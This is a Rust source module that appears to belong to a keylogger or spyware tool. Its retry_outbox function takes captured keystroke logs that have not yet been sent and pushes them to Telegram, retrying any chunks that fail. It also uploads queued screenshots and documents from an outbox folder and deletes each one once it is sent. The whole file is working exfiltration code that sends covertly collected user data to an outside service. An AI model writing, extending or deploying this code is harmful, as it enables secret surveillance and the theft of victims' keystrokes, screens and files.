//! Outbox retry: pending keylog chunks plus queued screenshot/document files
//! (mirrors `retry_outbox`).

use crate::globals;
use crate::media;
use crate::telegram;
use crate::utils::{self, log_message};
use std::sync::Mutex;

pub fn retry_outbox() {
    let outbox = utils::outbox_dir();
    if !std::path::Path::new(&outbox).exists() {
        return;
    }
    log_message("Scanning outbox for retries...");

    let pending_path = utils::keylog_pending_path();
    let pending_name = utils::basename(&pending_path);
    let pending_size = std::fs::metadata(&pending_path).map(|m| m.len()).unwrap_or(0);
    if pending_size > 0 {
        // Claim the file: read it and take it out of the outbox under the same lock the
        // producers use, so a chunk appended while we send is not overwritten.
        let content = {
            let _guard = globals::g().outbox_pending_lock.lock().unwrap();
            let content = std::fs::read_to_string(&pending_path).unwrap_or_default();
            if let Err(e) = std::fs::remove_file(&pending_path) {
                log_message(&format!("Error removing pending keylog file: {}", e));
            }
            content
        };

        if !content.trim().is_empty() {
            let failed: Mutex<Vec<String>> = Mutex::new(Vec::new());
            if telegram::send_telegram_message(&content, false, None, Some(&failed)) {
                log_message("Successfully sent pending keylogs from outbox");
            } else {
                let failed_chunks = failed.into_inner().unwrap_or_default();
                let _guard = globals::g().outbox_pending_lock.lock().unwrap();
                let leftover = std::fs::read_to_string(&pending_path).unwrap_or_default();
                let rebuilt = format!("{}{}", failed_chunks.join(""), leftover);
                match std::fs::write(&pending_path, rebuilt) {
                    Ok(_) => log_message(&format!(
                        "Failed to send {} keylog chunk(s) from outbox; kept them for the next retry",
                        failed_chunks.len()
                    )),
                    Err(e) => log_message(&format!(
                        "Error rewriting pending keylog file: {}",
                        e
                    )),
                }
            }
        }
    }

    let entries = match std::fs::read_dir(&outbox) {
        Ok(rd) => rd,
        Err(e) => {
            log_message(&format!("Error scanning outbox files: {}", e));
            return;
        }
    };

    for entry in entries.flatten() {
        let name = entry.file_name().to_string_lossy().to_string();
        if name == pending_name {
            continue;
        }
        let path = entry.path();
        let meta = match std::fs::metadata(&path) {
            Ok(m) if m.is_file() => m,
            _ => continue,
        };
        let _ = meta;
        let path_str = path.to_string_lossy().to_string();
        let lower = name.to_lowercase();
        let sent = if lower.ends_with(".png") || lower.ends_with(".bmp") {
            media::send_photo_single(&path_str, "")
        } else {
            // send_document() deletes the file on success and leaves it queued otherwise.
            media::send_document(&path_str)
        };
        if sent {
            log_message(&format!(
                "Successfully sent queued file from outbox: {}",
                name
            ));
            if let Err(e) = std::fs::remove_file(&path) {
                log_message(&format!(
                    "Error removing {} after retry success: {}",
                    name, e
                ));
            }
        }
    }
}
